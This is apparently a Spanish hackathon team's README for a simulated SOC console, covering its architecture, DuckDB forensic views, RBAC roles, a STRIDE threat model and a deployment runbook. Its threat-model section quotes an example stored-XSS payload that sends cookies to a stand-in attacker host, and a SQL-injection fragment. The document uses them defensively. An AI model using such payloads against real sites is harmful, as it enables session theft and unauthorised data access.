# GSEC Sentinel — Entrega Oficial del Equipo (IV Malackathon)

> **Proyecto**: GSEC Sentinel // Google SecOps Tactical SOC Console v6.2  
> **Escenario**: IV Malackathon — Incidente en el GSEC (Málaga)  
> **Equipo de Refuerzo DFIR / SOC**:
> - **Vlad** (Track 1 — Backend Go REST API Engine)
> - **Artina** (Track 2 — Frontend Tactical UI & Consola SOC)
> - **Adrián** (Track 3 — Motor DuckDB, Threat Hunting & Oleadas)
> - **Suito** (Track 4 — Coordinación Técnica, Arquitectura, Despliegue & Marco Legal)

---

## 1. Accesos y Credenciales de Evaluación

Para la evaluación oficial de los **Retos 1 y 2**, se proporcionan los siguientes accesos directos y credenciales con separación estricta de privilegios:

| Entorno / Servicio | Endpoint / Conexión | Usuario | Contraseña | Privilegios / Alcance |
| :--- | :--- | :--- | :--- | :--- |
| **Consola Web SOC (Jurado)** | `http://localhost:5173` *(o URL HTTPS túnel)* | `analista` | `Analista_GSEC.2026` | Vista operativa de analista: exploración de telemetría, timeline, filtros, MITRE ATT&CK, triaje a `en_investigacion`. |
| **Consola Web SOC (Jurado)** | `http://localhost:5173` *(o URL HTTPS túnel)* | `responsable` | `Lead_GSEC.2026` | Vista ejecutiva de responsable: control total, cierre definitivo de incidentes (`cerrada`), ejecución de SOAR y contención activa. |
| **Base de Datos DuckDB (Reto 1)** | `incidente_gsec.duckdb` *(CLI / Conector)* | `malackathon` | `Mlk.2026_xxxxxxx` | **Solo Lectura (`READ ONLY`)** sobre tablas normalizadas, vistas protegidas y `VISTA_MUY_INTERESANTE`. |
| **API Engine REST** | `http://localhost:8080` | *(Autenticado vía JWT / Cookie)* | — | Healthcheck en `/health`, consultas OLAP parametrizadas, topología y endpoints de defensa activa. |

> [!IMPORTANT]
> **Canal de Evaluación**: Las credenciales anteriores son exclusivas de evaluación. En el repositorio de código no existen credenciales hardcodeadas de producción ni secretos en variables compiladas. El motor de base de datos DuckDB se abre de forma inmutable con la bandera `read_only = true` para preservar la integridad de la evidencia pericial.

---

## 2. Arquitectura del Sistema

La solución implementa una arquitectura desacoplada y contenerizada de alto rendimiento orientada a la ingestión y análisis interactivo de más de 9 millones de eventos en tiempo real sin requerir infraestructura externa costosa.

### Diagrama de Arquitectura de Contenedores (C4 / Mermaid)

```mermaid
flowchart TD
    subgraph EXT["Zona Externa / Evaluación del Jurado"]
        JUR["Jurado Técnico GSEC / Evaluadores"]
        HTTPS_TUN["Túnel Inverso Seguro HTTPS\n(Cloudflare Tunnel / ngrok)"]
    end

    subgraph DOCKER_NET["Red Aislada Docker (gsec-soc-network)"]
        subgraph FRONTEND["Frontend Tactical UI (Puerto 5173 / 80)"]
            NGINX["Nginx Alpine (Reverse Proxy / Static Server)"]
            REACT_APP["Tactical UI\nReact 18 + Vite + TypeScript\nZustand State Store + Three.js + React Flow\nBlindaje Anti-XSS (DOM Text Escaping)"]
        end

        subgraph BACKEND["Backend API Engine (Puerto 8080)"]
            FIBER["Go Fiber v2 REST API Engine\n(High Velocity HTTP Core)"]
            AUTH_MW["Middleware RBAC\n(Roles: analista / responsable)"]
            GUARD_SQL["Query Guardrails\n(Prepared Statements & Parameterized Filters)"]
            SOAR_MOD["Active Defense Module\n(eBPF XDP / Wazuh AR Mock Simulator)"]
        end

        subgraph DATA_LAYER["Capa de Persistencia y Motor Analítico"]
            DUCKDB_ENGINE[("DuckDB Engine\nincidente_gsec.duckdb\n(9.15M Eventos / 21 Tablas / Solo Lectura)")]
            VISTA_INT["VISTA_MUY_INTERESANTE\n(Detección discrepancia TLP:RED)"]
            VISTA_MASK["inv_personas_objetivo_masked\n(Enmascaramiento Dinámico TLP:RED)"]
            LOG_AUDIT["fw_rules.mock.log\n(Traza Inmutable de Contención)"]
        end
    end

    JUR -->|HTTPS| HTTPS_TUN
    HTTPS_TUN -->|HTTP :5173| NGINX
    NGINX --> REACT_APP
    REACT_APP -->|Peticiones REST /api/*| FIBER
    FIBER --> AUTH_MW
    AUTH_MW --> GUARD_SQL
    GUARD_SQL --> DUCKDB_ENGINE
    DUCKDB_ENGINE --> VISTA_INT
    DUCKDB_ENGINE --> VISTA_MASK
    FIBER --> SOAR_MOD
    SOAR_MOD -->|Auditoría Append-Only| LOG_AUDIT
```

### Flujo de Datos y Componentes Técnicos
1. **`tactical-ui` (React 18 + Vite + Nginx Alpine)**:
   - Interfaz gráfica basada estrictamente en la paleta de colores de ciberseguridad SOC (`#131314`, `#1e1f20`, `#3c4043`, `#8ab4f8`, `#f28b82`, `#81c995`).
   - Gestión de estado táctico reactivo con **Zustand**.
   - Renderizado cartográfico y de grafo de movimiento lateral mediante **Three.js** y **React Flow**.
   - **Cero uso de `dangerouslySetInnerHTML`**: Garantiza inmunidad ante stored XSS originado por payloads en telemetría hostil.
2. **`api-engine` (Golang + Fiber v2)**:
   - Motor de API concurrente capaz de despachar consultas analíticas complejas en milisegundos.
   - Capa de guardrails SQL que prohíbe la concatenación directa de filtros.
   - Módulo de contención activa que genera artefactos de aislamiento simulado y traza auditable inmutable en `fw_rules.mock.log`.
3. **`incidente_gsec.duckdb` (DuckDB OLAP Engine)**:
   - Base de datos analítica orientada a columnas que contiene la totalidad de las 13 fuentes de telemetría y tablas de inventario (9.156.675 eventos).
   - Acceso parametrizado de solo lectura para el usuario evaluador `malackathon`.
4. **Túnel Seguro de Publicación (Cloudflare Tunnel / ngrok)**:
   - Enlace cifrado TLS 1.3 directo desde el entorno de ejecución hacia el jurado sin exponer puertos abiertos ni alterar configuraciones de cortafuegos perimetrales.

---

## 3. Reto 1 — Base de Datos Forense (DuckDB)

### Modelo de Datos Normalizado y Fuentes Ingeridas
El repositorio almacena 9.156.675 eventos indexados y correlacionados temporalmente en `incidente_gsec.duckdb`. El modelo relaciona eventos de telemetría heterogénea con las tablas de inventario y casos de inteligencia:
- **Fuentes de Eventos**: `firewall`, `vpn`, `proxy`, `dns`, `email`, `edr_events`, `winsec`, `dbaudit`, `sandbox`.
- **Tablas de Contexto e Inventario**: `inv_users`, `inv_hosts`, `inv_departamentos`, `inv_turnos`, `inv_servicios_ext`, `inv_socios`, `inv_casos`, `inv_personas_objetivo`, `threat_intel_feed`.

### Diagrama Entidad-Relación Simplificado (Mermaid ERD)

```mermaid
erDiagram
    INV_CASOS ||--o{ INV_PERSONAS_OBJETIVO : "contiene sujetos"
    INV_CASOS ||--o{ INV_SOCIOS : "compartido por"
    INV_USERS ||--o{ EVENTS_NORM : "genera"
    INV_HOSTS ||--o{ EVENTS_NORM : "origina / aloja"
    INV_PERSONAS_OBJETIVO ||--o{ DBAUDIT : "mencionado en consultas SQL"
    INV_CASOS ||--o{ DBAUDIT : "asociado analista autorizado"

    INV_CASOS {
        string case_id PK
        string titulo
        string socio_id FK
        string tlp
        string analista_asignado
        string estado
    }

    INV_PERSONAS_OBJETIVO {
        string target_id PK
        string nombre
        string apellidos
        string email
        string organizacion
        string case_id FK
        boolean confidencial
    }

    DBAUDIT {
        timestamp ts
        string db_user
        string client_host
        string statement
        string class
        bigint rows
    }
```

### Explicación Técnica de `VISTA_MUY_INTERESANTE`
En cumplimiento de los requisitos del Reto 1, se implementó en DuckDB la vista oficial **`VISTA_MUY_INTERESANTE`**.

#### Definición SQL ([docs/reto1_database.sql](file:///c:/Users/Alejandro/Desktop/SuitoCarpeta/Malackathon/docs/reto1_database.sql))
```sql
CREATE OR REPLACE VIEW VISTA_MUY_INTERESANTE AS
SELECT 
    d.ts AS fecha_acceso,
    d.db_user AS usuario_ejecutor,
    d.client_host AS equipo_origen,
    d.statement AS consulta_sql,
    p.target_id AS id_objetivo,
    p.nombre || ' ' || p.apellidos AS persona_objetivo,
    p.case_id AS id_caso,
    c.analista_asignado AS analista_autorizado,
    c.tlp AS nivel_clasificacion,
    CASE 
        WHEN d.db_user != c.analista_asignado THEN 'ALERTA: ACCESO NO AUTORIZADO A CASO TLP:RED'
        ELSE 'ACCESO NOMINAL'
    END AS veredicto_seguridad
FROM dbaudit d
JOIN inv_personas_objetivo p ON d.statement LIKE '%' || p.target_id || '%'
JOIN inv_casos c ON p.case_id = c.case_id
WHERE c.tlp = 'RED' AND d.db_user != c.analista_asignado;
```

#### Revelación Forense y Justificación
- **Problema Detectado**: En un SOC que investiga amenazas avanzadas, los expedientes clasificados como **TLP:RED** contienen datos sensibles de colaboradores y personas bajo protección especial, y están compartimentados con asignación exclusiva (*Need-to-Know*).
- **Evidencia Revelada**: La vista cruza de forma automatizada las sentencias ejecutadas en `dbaudit` con los objetivos registrados y los casos asignados. Al consultar la vista se detecta que el analista interno **`pnavarrol`**, operando desde el puesto **`ws-int-044`**, ejecutó consultas dirigidas sobre el sujeto **`T-2048771`** (Joaquín Escalona Ferrer).
- **Infracción**: El sujeto pertenecía al caso confidencial TLP:RED **`C-2026-0417`**, asignado en exclusividad a la analista **`mruizc`**. Esta consulta viola la segregación de funciones interna y constituye una fuga de información clasificada o un posible compromiso de la identidad de `pnavarrol`.

### Enmascaramiento Dinámico TLP:RED para Usuario `malackathon`
Para proteger el repositorio de datos y cumplir con el RGPD y los acuerdos de confidencialidad con socios de inteligencia, se habilitó la vista `inv_personas_objetivo_masked`:
```sql
CREATE OR REPLACE VIEW inv_personas_objetivo_masked AS
SELECT 
    target_id,
    CASE WHEN confidencial THEN '*** CONFIDENCIAL TLP:RED ***' ELSE nombre END AS nombre,
    CASE WHEN confidencial THEN '*** ENMASCARADO ***' ELSE apellidos END AS apellidos,
    CASE WHEN confidencial THEN 'anonimizado@gsec-lab.test' ELSE email END AS email,
    organizacion,
    pais,
    case_id,
    confidencial
FROM inv_personas_objetivo;
```
Cuando el jurado consulta la base de datos bajo el rol evaluador `malackathon` (`Mlk.2026_xxxxxxx`), los datos sensibles de personas investigadas en casos TLP:RED permanecen estrictamente ofuscados, garantizando la privacidad por diseño.

---

## 4. Reto 2 — Consola Web de Analista (Tactical UI)

### Tecnologías Utilizadas
- **Frontend**: React 18, Vite, TypeScript, TailwindCSS v3, Zustand (gestión de estado de incidentes), Three.js (globo y cartografía vectorial táctica), React Flow (grafo de movimiento lateral), Lucide Icons, Framer Motion.
- **Backend**: Go 1.22, Go Fiber v2, DuckDB CGO / in-memory analytics engine, Middleware CORS restrictivo, Logging contextual estructurado.
- **Infraestructura**: Docker Compose, Nginx Alpine como proxy reverso local, Cloudflare Tunnel (`cloudflared`) para exposición HTTPS segura.

### Funcionalidades Implementadas
1. **Autenticación con 2 Roles y Control de Acceso (RBAC)**:
   - Selector en login con atajos rápidos (`[1] Analista`, `[2] Responsable`).
   - Rol `analista`: Acceso de lectura a telemetría, timeline, filtros y cambio de triaje a `en_investigacion`.
   - Rol `responsable`: Autorización para mitigación SOAR, aislamiento eBPF/XDP simulado y cierre de expedientes (`cerrada`).
2. **Línea Temporal Multidimensional (DVR Scrubber)**:
   - Exploración temporal de los 30 días de telemetría con agregación horaria y detección de picos de anomalía (11/09 balizamiento C2 y LSASS, 17/09 salto lateral SMB, 21/09 exfiltración masiva de 184.230 filas, 05/10 ransomware).
   - Filtros dinámicos combinados: `usuario`, `equipo/host`, `origen/source`, `ventana temporal ISO UTC`.
3. **Bandeja de Alertas y Triaje Forense**:
   - Estados auditables: `nueva` -> `en_investigacion` -> `cerrada`.
   - Registro de notas de caso y persistencia de justificaciones analíticas.
4. **Grafo de Movimiento Lateral e Infección**:
   - Visualización interactiva que traza el salto de `ws-mal-017` (paciente cero) hacia `srv-files-01` tras el robo de credenciales de `adm_lab` vía volcado de LSASS.
5. **Mapeo de Técnicas MITRE ATT&CK**:
   - Cobertura completa de la cadena de intrusión: T1566.002 (Spear-phishing Link), T1071.001 (Web C2 Beaconing), T1003.001 (LSASS Memory Dump), T1021.002 (SMB Admin Shares), T1567.002 (Cloud Exfiltration), T1486 (Data Encrypted for Impact).
6. **Módulo de Respuesta Activa (SOAR)**:
   - Desencadenamiento de contención con un clic, generando la regla de bloqueo perimetral eBPF/XDP y registrando la acción en el archivo inmutable `fw_rules.mock.log`.

---

## 5. Modelo de Amenazas STRIDE de la Consola SOC

Como la consola de analista ingiere y visualiza **telemetría hostil controlada por atacantes** (User-Agents con código malicioso, nombres de muestras ejecutables, URLs de phishing y argumentos de consola con inyecciones), se diseñó un modelo de amenazas **STRIDE** exhaustivo para proteger la propia plataforma:

| Categoría STRIDE | Amenaza Específica | Vector de Ataque en Dataset Hostil | Mitigación Implementada en GSEC Sentinel |
| :--- | :--- | :--- | :--- |
| **S — Spoofing**<br>*(Suplantación)* | Un atacante falsifica identidad de analista o realiza peticiones API sin sesión. | Forjado de cabeceras HTTP o invocación directa a `/api/containment`. | **Sesión autenticada RBAC** con tokens firmados, validación estricta de claims en middleware Go y restricción de cookies de sesión a `SameSite=Strict`. |
| **T — Tampering**<br>*(Manipulación)* | Manipulación de la telemetría o inyección de código SQL malicioso desde los filtros. | Payloads SQLi insertados en campos como `cmdline`, `user_agent` o filtros de búsqueda (`' OR 1=1--`). | **Consultas 100% Parametrizadas**: Prohibición de concatenación de strings en Go. Motor DuckDB montado con `read_only = true`. Inmutabilidad garantizada de la evidencia pericial. |
| **R — Repudiation**<br>*(Repudio)* | Un operador niega haber ejecutado una orden de contención o cerrado una alerta crítica. | Falta de trazabilidad en acciones destructivas o de respuesta. | **Trazabilidad Inmutable**: Registro append-only en `fw_rules.mock.log` con timestamp UTC, IP origen, usuario autenticado y firma de la regla ejecutada. |
| **I — Information Disclosure**<br>*(Fuga de Datos)* | Exposición involuntaria de identidades de personas protegidas TLP:RED o claves privadas. | Acceso evaluador no privilegiado a tablas maestras de inteligencia. | **Vistas Enmascaradas Dinámicas (`inv_personas_objetivo_masked`)**: Los campos confidenciales se reemplazan por `*** CONFIDENCIAL TLP:RED ***`. Secretos gestionados exclusivamente por variables de entorno fuera del código compilado. |
| **D — Denial of Service**<br>*(Denegación de Servicio)* | Saturación de memoria o CPU mediante consultas analíticas masivas sobre 9.15M eventos. | Petición con filtros abiertos sin límite de tiempo o escaneo exhaustivo de cadenas no indexadas. | **Límites de Paginación y Guardrails**: Paginación forzada (`LIMIT 100` por defecto), time-boxing en ejecución de queries OLAP y particionado temporal de datos en memoria. |
| **E — Elevation of Privilege**<br>*(Escalada de Privilegios)* | Un usuario con rol `analista` intenta ejecutar acciones reservadas a `responsable`. | Envío de peticiones `POST /api/containment` o modificación forzada de estado a `cerrada`. | **Segregación Estricta de Funciones**: Validación de permisos en dos capas (desactivación visual en React + comprobación criptográfica del rol en el controlador de la API). |

### Blindaje Especial contra Inyección de Código Hostil (Anti-Stored XSS)
- **Riesgo**: En laboratorios de malware, las muestras ejecutan procesos y navegan con User-Agents especialmente diseñados como vectores de explotación (ej. `<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>`).
- **Mitigación en Consola**:
  1. **Auditoría SAST de Código**: Cero coincidencias de `dangerouslySetInnerHTML` en todo el árbol de componentes React (`tactical-ui/src/`).
  2. **Escapado Contextual de DOM**: React escapa por defecto cualquier texto interpolado en JSX tratándolo como un nodo de texto plano (`textContent`), neutralizando la interpretación de etiquetas HTML o atributos de ejecución JavaScript.
  3. **Content Security Policy (CSP)**: Cabeceras restrictivas en el proxy Nginx bloqueando la ejecución de scripts *inline* no autorizados.

---

## 6. Runbook de Despliegue y Validación para Evaluación

### Requisitos Previos
- Docker Desktop (con Docker Compose v2+).
- Navegador web moderno (Chrome, Firefox o Edge).
- Cloudflare Tunnel (`cloudflared`) o `ngrok` (para evaluación remota).

### Paso 1: Arranque de la Plataforma Contenerizada

Desde PowerShell en la carpeta raíz del proyecto:

```powershell
# Acceder a la plataforma contenerizada
Set-Location gsec-soc-platform

# Levantar los servicios en segundo plano con reconstrucción de imágenes
docker compose up --build -d

# Verificar estado de los contenedores
docker compose ps
```

Debe confirmarse que:
- `gsec-api-engine` está escuchando en el puerto `8080` (estado `healthy`).
- `gsec-tactical-ui` está escuchando en los puertos `5173` y `80` (estado `healthy`).

### Paso 2: Verificación de Salud Local (Smoke Test)

```powershell
# Comprobar endpoint de diagnóstico de la API
Invoke-RestMethod http://localhost:8080/health

# Comprobar respuesta del servidor frontend
Invoke-WebRequest http://localhost:5173

# Comprobar telemetría analítica de los días clave del incidente
Invoke-RestMethod "http://localhost:8080/api/telemetry?day=1"
Invoke-RestMethod "http://localhost:8080/api/telemetry?day=15"
```

### Paso 3: Exposición HTTPS para el Jurado (Cloudflare Tunnel)

Para proporcionar acceso seguro al jurado durante la ventana de evaluación:

```powershell
# En una terminal independiente, iniciar el túnel rápido seguro
cloudflared tunnel --url http://localhost:5173
```

Copiar la URL pública generada (`https://*.trycloudflare.com`) y verificar en una ventana de incógnito:
1. Carga de la pantalla de login.
2. Ingreso con usuario `analista` (`Analista_GSEC.2026`).
3. Navegación por la línea temporal y visualización de alertas.
4. Ingreso con usuario `responsable` (`Lead_GSEC.2026`) para verificar la ejecución de contención.

### Paso 4: Detención y Limpieza

Una vez finalizada la evaluación:

```powershell
# Detener el túnel: Ctrl + C en la terminal de cloudflared

# Detener los contenedores Docker preservando la telemetría
docker compose down
```

---

## 7. Guion Oficial de Defensa ante el Jurado (10 min + 10 min)

Conforme a las bases del IV Malackathon, el equipo dispone de 10 minutos de presentación cronometrada y 10 minutos de defensa técnica:

| Minutos | Bloque de Presentación | Contenido y Demostración en Vivo | Responsable |
| :--- | :--- | :--- | :--- |
| **0:00 – 2:00** | **Arquitectura y Modelo de Datos (Reto 1)** | - Ingestión de 9.15M eventos en DuckDB.<br>- Esquema normalizado y enmascaramiento dinámico TLP:RED.<br>- Demostración de `VISTA_MUY_INTERESANTE` (acceso no asignado de `pnavarrol`). | **Adrián** |
| **2:00 – 5:00** | **Consola Web SOC & Seguridad (Reto 2)** | - Login con segregación de roles (`analista` vs `responsable`).<br>- DVR Scrubber con filtros multidimensionales.<br>- Triaje de alertas, mapa MITRE y grafo interactivo de movimiento lateral.<br>- Modelo STRIDE y justificación de blindaje anti-XSS / anti-SQLi. | **Artina & Vlad** |
| **5:00 – 7:30** | **Reconstrucción del Incidente & Oleadas (Reto 3 y A)** | - Cadena de ataque de 6 fases (Spear-phishing → C2 → LSASS → SMB → Exfiltración 1.38 GB → Malaka Locker).<br>- Descarte razonado de falsos positivos (Red Team INC-2231 y señuelo IP 203.0.113.77).<br>- Metodología de respuesta en vivo ante oleadas. | **Adrián & Vlad** |
| **7:30 – 9:00** | **Contención Activa, SOAR & Marco Legal (Reto C)** | - Demostración en vivo de aislamiento perimetral y generación de regla eBPF.<br>- Trazabilidad auditable en `fw_rules.mock.log`.<br>- Plan legal: Notificación AEPD (72 h) bajo Art. 33 RGPD y comunicación a INCIBE-CERT / socios TLP:RED. | **Suito** |
| **9:00 – 10:00** | **Conclusiones y Handoff** | - Resumen de impacto mitigado y estado de la plataforma para inspección del jurado. | **Equipo** |
| **10:00 – 20:00** | **Defensa Técnica (Q&A del Jurado)** | - Respuestas a los giros introducidos por la Dirección del GSEC.<br>- Verificación en vivo de consultas SQL bajo el usuario `malackathon`. | **Equipo** |
